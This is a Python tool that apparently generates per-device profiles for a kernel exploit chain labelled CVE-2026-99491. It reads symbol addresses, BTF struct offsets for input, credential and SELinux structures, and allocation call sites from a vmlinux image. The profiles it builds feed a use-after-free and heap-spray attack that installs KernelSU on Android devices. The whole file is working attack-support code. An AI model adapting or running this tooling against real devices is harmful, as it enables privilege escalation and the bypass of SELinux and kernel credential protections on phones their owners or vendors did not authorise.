#!/usr/bin/env python3
"""Build a per-device CVE-2026-99491 profile from a device vmlinux + KSU LKM.

Inputs:
  --vmlinux  the exact kernel ELF (with .symtab and preferably .BTF)
  --ko       the KernelSU v3.3.2 LKM selected for this kernel's KMI
  --release  exact `uname -r` string the device reports
  --device   ro.product.device (or * for a family-wide manual profile)

What is derived automatically:
  * link-time addresses of every symbol the KSU module imports (plus init_cred)
  * struct field offsets from .BTF (input_dev, uhid_device, input_handle,
    input_handler, evdev, evdev_client, cred, avc_node)
  * kmem allocation call-site low-21-bit values from disassembly (best effort)

What still needs research/validation for a new KMI or ROM:
  * exploit tuning constants copied from the baseline profile (C_OFF_*, OFF_*,
    SPRAY_*, BLOB_REQ_*, SID_INIT_PROFILE ...)
  * whether the wacom UAF chain, tracefs access and SELinux path behave the same
A generated profile must be tested on the target build before it is trusted.
"""
import argparse
import json
import os
import re
import struct
import subprocess
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
BASELINE = os.path.join(ROOT, 'profiles', 'reference-redmi-k70-5.15.178.json')

# Macro names whose change can silently corrupt the exploit.
REQUIRED = [
    'SYM_UHID_WORKER', 'SYM_EVDEV_EVENTS', 'SYM_EVDEV_EVENTS_JT',
    'SYM_SELINUX_BLOB_SIZES', 'SYM_SELINUX_STATE',
    'UHID_WAITQ_SELF',
    'DEV_EVBIT', 'DEV_SWBIT', 'DEV_SW', 'DEV_ABSBIT', 'DEV_ABSINFO',
    'DEV_EVENT', 'DEV_GRAB', 'DEV_EVENT_LOCK', 'DEV_H_LIST',
    'DEV_NUM_VALS', 'DEV_MAX_VALS', 'DEV_VALS', 'DEV_TIMESTAMP0',
    'DEV_TIMESTAMP', 'DEV_INHIBITED',
    'HD_PRIVATE', 'HD_DEV', 'HD_HANDLER',
    'HR_EVENT', 'HR_EVENTS', 'HR_FILTER',
    'EVD_GRAB', 'CLI_HEAD', 'CLI_TAIL', 'CLI_PACKET_HEAD',
    'CLI_BUFFER_LOCK', 'CLI_CLK_TYPE', 'CLI_REVOKED', 'CLI_BUFSIZE',
    'CLI_BUFFER', 'CRED_REQ', 'CRED_SITE_LOW21',
    'AVC_SITE_LOW21', 'AVC_FLAGS_OFF',
]


# --------------------------------------------------------------------------
# Minimal ELF64 little-endian reader (enough for vmlinux .symtab and a .ko)
# --------------------------------------------------------------------------
class Elf:
    def __init__(self, path):
        self.path = path
        with open(path, 'rb') as f:
            self.data = f.read()
        if len(self.data) < 64 or self.data[:4] != b'\x7fELF':
            raise SystemExit(f'{path}: not an ELF file')
        if self.data[4] != 2 or self.data[5] != 1:
            raise SystemExit(f'{path}: need ELF64 little-endian')
        e_shoff = struct.unpack_from('<Q', self.data, 0x28)[0]
        e_shentsize, e_shnum, e_shstrndx = struct.unpack_from('<HHH', self.data, 0x3a)
        if e_shentsize < 64 or e_shnum == 0:
            raise SystemExit(f'{path}: no section headers')
        self.sections = []
        for i in range(e_shnum):
            off = e_shoff + i * e_shentsize
            sh = struct.unpack_from('<IIQQQQIIQQ', self.data, off)
            self.sections.append({
                'name_off': sh[0], 'type': sh[1], 'flags': sh[2], 'addr': sh[3],
                'offset': sh[4], 'size': sh[5], 'link': sh[6], 'info': sh[7],
                'align': sh[8], 'entsize': sh[9],
            })
        shstr = self.sections[e_shstrndx]
        names = self.data[shstr['offset']:shstr['offset'] + shstr['size']]
        for s in self.sections:
            n = s['name_off']
            end = names.find(b'\0', n)
            s['name'] = names[n:end].decode('utf-8', 'replace') if end >= 0 else ''
        self.symtab = []
        self.by_name = {}
        self.section_data = {}
        for s in self.sections:
            if s['type'] == 8 and s['size'] > 0:  # SHT_NOBITS
                self.section_data[s['name']] = None
            else:
                self.section_data[s['name']] = self.data[s['offset']:s['offset'] + s['size']]
        self._read_symbols()

    def _read_symbols(self):
        symsec = next((s for s in self.sections if s['type'] == 2), None)  # SHT_SYMTAB
        if not symsec:
            return
        if symsec['link'] >= len(self.sections):
            return
        strsec = self.sections[symsec['link']]
        strs = self.data[strsec['offset']:strsec['offset'] + strsec['size']]
        entsize = symsec['entsize'] or 24
        n = symsec['size'] // entsize
        for i in range(n):
            off = symsec['offset'] + i * entsize
            st_name, st_info, st_other, st_shndx, st_value, st_size = \
                struct.unpack_from('<IBBHQQ', self.data, off)
            if st_name == 0:
                name = ''
            else:
                end = strs.find(b'\0', st_name)
                name = strs[st_name:end].decode('utf-8', 'replace') if end >= 0 else ''
            rec = {'name': name, 'value': st_value, 'size': st_size,
                   'shndx': st_shndx, 'info': st_info}
            self.symtab.append(rec)
            if name and st_shndx != 0 and st_value:
                # Prefer the first; mcount/CFI aliases are rare for these names.
                self.by_name.setdefault(name, rec)

    def defined_symbols(self):
        return {r['name']: r for r in self.symtab
                if r['name'] and r['shndx'] != 0 and r['value']}

    def undefined_symbols(self):
        out = []
        for r in self.symtab:
            if r['shndx'] == 0 and r['name'] and r['info']:
                if r['name'] not in out:
                    out.append(r['name'])
        return out

    def section(self, name):
        return self.section_data.get(name)


# --------------------------------------------------------------------------
# Minimal BTF reader (struct/union members and sizes)
# --------------------------------------------------------------------------
class BTF:
    def __init__(self, blob):
        if not blob or len(blob) < 24:
            raise SystemExit('vmlinux has no usable .BTF section')
        magic, ver, flags, hdr_len, type_off, type_len, str_off, str_len = \
            struct.unpack_from('<HBBIIIII', blob, 0)
        if magic != 0xeb9f:
            raise SystemExit(f'bad BTF magic {magic:#x}')
        self.types = [None]  # ids start at 1
        types_at = hdr_len + type_off
        strings_at = hdr_len + str_off
        self.strings = blob[strings_at:strings_at + str_len]

        def s(off):
            if off >= len(self.strings):
                return ''
            end = self.strings.find(b'\0', off)
            if end < 0:
                end = len(self.strings)
            return self.strings[off:end].decode('utf-8', 'replace')

        off = types_at
        end = types_at + type_len
        while off + 12 <= end:
            name_off, info, size_type = struct.unpack_from('<III', blob, off)
            off += 12
            vlen = info & 0xffff
            kind = (info >> 24) & 0x1f
            kflag = info >> 31
            rec = {'name': s(name_off), 'kind': kind, 'size_type': size_type,
                   'kflag': kflag, 'vlen': vlen, 'members': []}
            if kind in (4, 5):
                for _ in range(vlen):
                    mn, mt, mo = struct.unpack_from('<III', blob, off)
                    off += 12
                    bit_off = mo & 0xffffff if kflag else mo
                    rec['members'].append((s(mn), mt, bit_off))
            elif kind == 1:
                off += 4
            elif kind == 3:
                off += 12
            elif kind == 6:
                off += 8 * vlen
            elif kind == 13:
                off += 8 * vlen
            elif kind == 14:
                off += 4
            elif kind == 15:
                off += 12 * vlen
            elif kind == 17:
                off += 4
            elif kind == 19:
                off += 12 * vlen
            elif kind in (2, 7, 8, 9, 10, 11, 12, 16, 18):
                pass
            else:
                raise SystemExit(f'BTF: unsupported kind {kind} at offset {off}')
            self.types.append(rec)
        self.by_name = {}
        for i, t in enumerate(self.types):
            if t and t['kind'] in (4, 5) and t['name']:
                self.by_name.setdefault(t['name'], i)

    def resolve(self, tid):
        seen = 0
        while tid and seen < 32:
            t = self.types[tid]
            if t['kind'] in (8, 9, 10, 11, 12, 18):
                tid = t['size_type']
                seen += 1
                continue
            return tid
        return tid

    def struct_id(self, name):
        tid = self.by_name.get(name)
        if not tid:
            raise KeyError(f'struct {name} not in BTF')
        return tid

    def struct_size(self, name):
        return self.types[self.struct_id(name)]['size_type']

    def offset(self, root, path):
        tid = self.struct_id(root)
        total = 0
        for field in path:
            tid = self.resolve(tid)
            t = self.types[tid]
            if t['kind'] not in (4, 5):
                raise KeyError(f'{root}: {".".join(path)} stops at non-struct')
            found = None
            for mn, mt, bit_off in t['members']:
                if mn == field:
                    found = (mt, bit_off)
                    break
            if not found:
                raise KeyError(f'struct {root}: missing field '
                               f'{".".join(path)}')
            total += found[1]
            tid = found[0]
        return total // 8

    def member_type(self, root, field):
        tid = self.resolve(self.struct_id(root))
        for mn, mt, _ in self.types[tid]['members']:
            if mn == field:
                return self.resolve(mt)
        raise KeyError(f'struct {root}: missing field {field}')


def hexu(v):
    return f'{v:#x}ULL'


def ints(v):
    return str(int(v))


def derive_offsets(btf):
    m = {}
    direct = {
        'DEV_EVBIT': ('input_dev', ['evbit']),
        'DEV_SWBIT': ('input_dev', ['swbit']),
        'DEV_SW': ('input_dev', ['sw']),
        'DEV_ABSBIT': ('input_dev', ['absbit']),
        'DEV_ABSINFO': ('input_dev', ['absinfo']),
        'DEV_EVENT': ('input_dev', ['event']),
        'DEV_GRAB': ('input_dev', ['grab']),
        'DEV_EVENT_LOCK': ('input_dev', ['event_lock']),
        'DEV_H_LIST': ('input_dev', ['h_list']),
        'DEV_NUM_VALS': ('input_dev', ['num_vals']),
        'DEV_MAX_VALS': ('input_dev', ['max_vals']),
        'DEV_VALS': ('input_dev', ['vals']),
        'DEV_TIMESTAMP0': ('input_dev', ['timestamp']),
        'DEV_INHIBITED': ('input_dev', ['inhibited']),
        'HD_PRIVATE': ('input_handle', ['private']),
        'HD_DEV': ('input_handle', ['dev']),
        'HD_HANDLER': ('input_handle', ['handler']),
        'HR_EVENT': ('input_handler', ['event']),
        'HR_EVENTS': ('input_handler', ['events']),
        'HR_FILTER': ('input_handler', ['filter']),
        'EVD_GRAB': ('evdev', ['grab']),
        'CLI_HEAD': ('evdev_client', ['head']),
        'CLI_TAIL': ('evdev_client', ['tail']),
        'CLI_PACKET_HEAD': ('evdev_client', ['packet_head']),
        'CLI_BUFFER_LOCK': ('evdev_client', ['buffer_lock']),
        'CLI_CLK_TYPE': ('evdev_client', ['clk_type']),
        'CLI_REVOKED': ('evdev_client', ['revoked']),
        'CLI_BUFSIZE': ('evdev_client', ['bufsize']),
        'CLI_BUFFER': ('evdev_client', ['buffer']),
        'CRED_SGID_OFF': ('cred', ['sgid']),
        'CRED_FSUID_OFF': ('cred', ['fsuid']),
        'CRED_CAPW1': ('cred', ['cap_permitted']),
        'CRED_CAPW2': ('cred', ['cap_permitted']),
        'CRED_CAPW3': ('cred', ['cap_permitted']),
        'AVC_FLAGS_OFF': ('avc_node', ['ae', 'avd', 'flags']),
    }
    missing = []
    for macro, (struct_name, path) in direct.items():
        try:
            v = btf.offset(struct_name, path)
        except KeyError as e:
            missing.append(str(e))
            continue
        if macro == 'CRED_CAPW1':
            v += 6
        elif macro == 'CRED_CAPW2':
            v += 10
        elif macro == 'CRED_CAPW3':
            v += 14
        elif macro == 'DEV_TIMESTAMP':
            v += 8
        m[macro] = ints(v)
    # timestamp[INPUT_CLK_MONO] is +8 from the array start.
    if 'DEV_TIMESTAMP0' in m:
        m['DEV_TIMESTAMP'] = ints(int(m['DEV_TIMESTAMP0'], 0) + 8)
    try:
        m['CRED_REQ'] = hexu(btf.struct_size('cred'))
    except KeyError as e:
        missing.append(str(e))
    try:
        uhid_waitq = btf.offset('uhid_device', ['waitq'])
        wq = btf.member_type('uhid_device', 'waitq')
        wq_struct = btf.types[wq]
        head = None
        for mn, mt, bo in wq_struct['members']:
            if mn == 'head':
                head = bo // 8
                break
        if head is None:
            raise KeyError('wait_queue_head has no head field')
        m['UHID_WAITQ_SELF'] = hexu(uhid_waitq + head)
    except KeyError as e:
        missing.append(str(e))
    return m, missing


# --------------------------------------------------------------------------
# Call-site extraction (low 21 bits of the instruction after a bl)
# --------------------------------------------------------------------------
ALLOC_RE = re.compile(r'(kmem_cache_alloc|kmalloc|kzalloc|__kmalloc)')


def call_sites(elf, fn, objdump):
    sym = elf.by_name.get(fn)
    if not sym or not sym['value']:
        raise KeyError(f'function {fn} not in symtab')
    start = sym['value']
    sized = sym['size']
    if not sized:
        nxt = min((r['value'] for r in elf.symtab
                   if r['value'] > start and r['name']), default=start + 0x1000)
        sized = min(nxt - start, 0x10000)
    cmd = [objdump, '-d', '--no-show-raw-insn',
           f'--start-address={start:#x}', f'--stop-address={start + sized:#x}',
           elf.path]
    p = subprocess.run(cmd, capture_output=True, text=True)
    if p.returncode != 0:
        raise SystemExit(f'{objdump} failed: {p.stderr.strip()}')
    sites = []
    by_addr = {r['value']: r['name'] for r in elf.symtab if r['value']}
    for line in p.stdout.splitlines():
        line = line.strip()
        mm = re.match(r'^([0-9a-fA-F]+):\s*bl\s+(?:0x([0-9a-fA-F]+)|<([^>]+)>)', line)
        if not mm:
            continue
        pc = int(mm.group(1), 16)
        if mm.group(2):
            tgt = int(mm.group(2), 16)
            tname = by_addr.get(tgt, '')
        else:
            tname = mm.group(3)
        if ALLOC_RE.search(tname):
            sites.append({'pc': pc, 'ret': pc + 4, 'low21': (pc + 4) & 0x1fffff,
                          'target': tname})
    return sites


def pick_site(elf, fn, override, objdump, label, pick_first=False):
    if override:
        return int(override, 16) & 0x1fffff, f'manual {label} site {override}'
    try:
        sites = call_sites(elf, fn, objdump)
    except KeyError as e:
        raise SystemExit(f'{e}; pass --{label}-site manually')
    uniq = {}
    for s in sites:
        uniq[s['low21']] = s
    if len(uniq) == 1:
        s = next(iter(uniq.values()))
        return s['low21'], f'{fn}: {s["target"]} at {s["pc"]:#x}'
    if len(uniq) > 1 and pick_first:
        first = min(uniq.values(), key=lambda s: s['pc'])
        return first['low21'], (f'{fn}: first of {len(uniq)} candidates '
                                f'({first["target"]}@{first["pc"]:#x}); '
                                f'verify on device')
    if not uniq:
        raise SystemExit(f'{fn}: no allocation call found; pass --{label}-site manually')
    cand = ', '.join(f'{v:#x} ({s["target"]}@{s["pc"]:#x})' for v, s in uniq.items())
    raise SystemExit(f'{fn}: ambiguous allocation sites: {cand}; '
                     f'pass --{label}-site manually')


# --------------------------------------------------------------------------
def main():
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument('--vmlinux', required=True)
    ap.add_argument('--ko', help='KernelSU v3.3.2 LKM for the same KMI')
    ap.add_argument('--release', required=True, help='exact uname -r string')
    ap.add_argument('--device', default='*', help='ro.product.device or *')
    ap.add_argument('--kmi', help='e.g. android13-5.15')
    ap.add_argument('--id', help='profile id (default derived from device/kernel)')
    ap.add_argument('--description', default='')
    ap.add_argument('--page-size', type=int, default=4096)
    ap.add_argument('--baseline', default=BASELINE)
    ap.add_argument('--out', required=True)
    ap.add_argument('--objdump', default='llvm-objdump')
    ap.add_argument('--cred-fn', default='prepare_creds')
    ap.add_argument('--blob-fn', default='lsm_cred_alloc')
    ap.add_argument('--avc-fn', default='avc_alloc_node')
    ap.add_argument('--cred-site', help='manual low21 hex for prepare_creds')
    ap.add_argument('--blob-site', help='manual low21 hex for lsm_cred_alloc')
    ap.add_argument('--avc-site', help='manual low21 hex for avc_alloc_node')
    ap.add_argument('--pick-first', action='store_true',
                    help='use the first allocation call when a function has several')
    ap.add_argument('--allow-missing', action='store_true')
    args = ap.parse_args()

    with open(args.baseline, encoding='utf-8') as f:
        base = json.load(f)
    macros = dict(base['macros'])

    elf = Elf(args.vmlinux)
    syms = elf.defined_symbols()

    # ---- exploit-side symbols -------------------------------------------
    def sym(*names):
        for n in names:
            if n in syms:
                return n, syms[n]['value']
        raise SystemExit('missing symbol: ' + ' / '.join(names))

    sym_worker, worker = sym('uhid_device_add_worker.cfi_jt',
                             'uhid_device_add_worker')
    _, ev_val = sym('evdev_events', 'evdev_events.cfi_jt')
    ev_jt = syms.get('evdev_events.cfi_jt', syms.get('evdev_events'))
    _, blob_val = sym('selinux_blob_sizes')
    _, state_val = sym('selinux_state')
    macros['SYM_UHID_WORKER'] = hexu(worker)
    macros['SYM_EVDEV_EVENTS'] = hexu(ev_val)
    macros['SYM_EVDEV_EVENTS_JT'] = hexu(ev_jt['value'])
    macros['SYM_SELINUX_BLOB_SIZES'] = hexu(blob_val)
    macros['SYM_SELINUX_STATE'] = hexu(state_val)

    # ---- KSU module imports --------------------------------------------
    ko_names = []
    if args.ko:
        ko = Elf(args.ko)
        ko_names = [n for n in ko.undefined_symbols()]
    else:
        print('[!] no --ko supplied: module symbol table not generated',
              file=sys.stderr)
    if ko_names:
        if 'init_cred' not in ko_names:
            ko_names.append('init_cred')
        missing_syms = [n for n in ko_names if n not in syms]
        if missing_syms:
            print(f'[!] {len(missing_syms)} KSU module symbols absent from '
                  f'vmlinux:', file=sys.stderr)
            for n in missing_syms[:40]:
                print('    ' + n, file=sys.stderr)
            if not args.allow_missing:
                raise SystemExit('module symbol set incomplete; use the exact '
                                 'vmlinux or --allow-missing to inspect')
        with open(args.out + '.syms', 'w') as f:
            for n in sorted(set(ko_names)):
                if n in syms:
                    f.write(f'{n} {syms[n]["value"]:#x}\n')
        print(f'[+] wrote {args.out}.syms '
              f'({sum(1 for n in set(ko_names) if n in syms)} symbols)')
    else:
        print('[!] no --ko supplied: module symbol table not generated',
              file=sys.stderr)

    # ---- BTF offsets ----------------------------------------------------
    btf_blob = elf.section('.BTF')
    btf = BTF(btf_blob)
    offs, miss = derive_offsets(btf)
    macros.update(offs)
    for x in miss:
        print('[!] BTF: ' + x, file=sys.stderr)

    # ---- call sites -----------------------------------------------------
    for label, fn, override, macro in (
        ('cred', args.cred_fn, args.cred_site, 'CRED_SITE_LOW21'),
        ('blob', args.blob_fn, args.blob_site, 'BLOB_SITE_LOW21'),
        ('avc', args.avc_fn, args.avc_site, 'AVC_SITE_LOW21'),
    ):
        try:
            v, why = pick_site(elf, fn, override, args.objdump, label,
                               args.pick_first)
            macros[macro] = f'{v:#x}UL'
            print(f'[+] {macro} = {v:#x} ({why})')
        except SystemExit as e:
            print('[!] ' + str(e), file=sys.stderr)
            macros.pop(macro, None)
            if macro == 'BLOB_SITE_LOW21':
                # Pair detection is optional; use a sentinel that cannot
                # collide with a real call-site low21 value.
                macros['BLOB_SITE_LOW21'] = '0xffffffffUL'
                print('[!] blob pairing disabled for this profile',
                      file=sys.stderr)

    macros['TR_PAGE'] = f'{args.page_size}UL'

    # ---- baseline tuning constants stay visible -------------------------
    # C_OFF_*, OFF_*, SPRAY_*, BLOB_REQ_*, SID_*, LBS_* are copied from the
    # baseline profile.  They are logic/tuning values, not derivable from BTF.
    missing_required = [k for k in REQUIRED if k not in macros]
    if missing_required:
        print('[!] unresolved required macros:', ', '.join(missing_required),
              file=sys.stderr)
        if not args.allow_missing:
            raise SystemExit('profile incomplete; fill the missing fields and '
                             'rerun gen_header.py (or use --allow-missing)')

    kmi = args.kmi or base.get('kmi', '')
    pid = args.id or f'oplus-{args.device}-{args.release.split("-")[0]}'
    profile = {
        'id': pid,
        'description': args.description or f'Auto-generated from {args.vmlinux}.',
        'kmi': kmi,
        'kernel_release': args.release,
        'device': args.device,
        'page_size': args.page_size,
        'base_profile': base.get('id', ''),
        'kernel_version': None,
        'fingerprint': None,
        'macros': {k: macros[k] for k in sorted(macros)},
        'ksu': base.get('ksu', {}),
        'missing': missing_required + miss,
        'notes': [
            'C_OFF_*/OFF_*/SPRAY_*/BLOB_REQ_* and SID_* came from the baseline; '
            'validate them on this build.',
            'Run on a test device first; a wrong offset can panic the kernel.',
        ],
    }
    os.makedirs(os.path.dirname(os.path.abspath(args.out)), exist_ok=True)
    with open(args.out, 'w', encoding='utf-8') as f:
        json.dump(profile, f, ensure_ascii=False, indent=2)
    print(f'[+] wrote {args.out}')


if __name__ == '__main__':
    main()
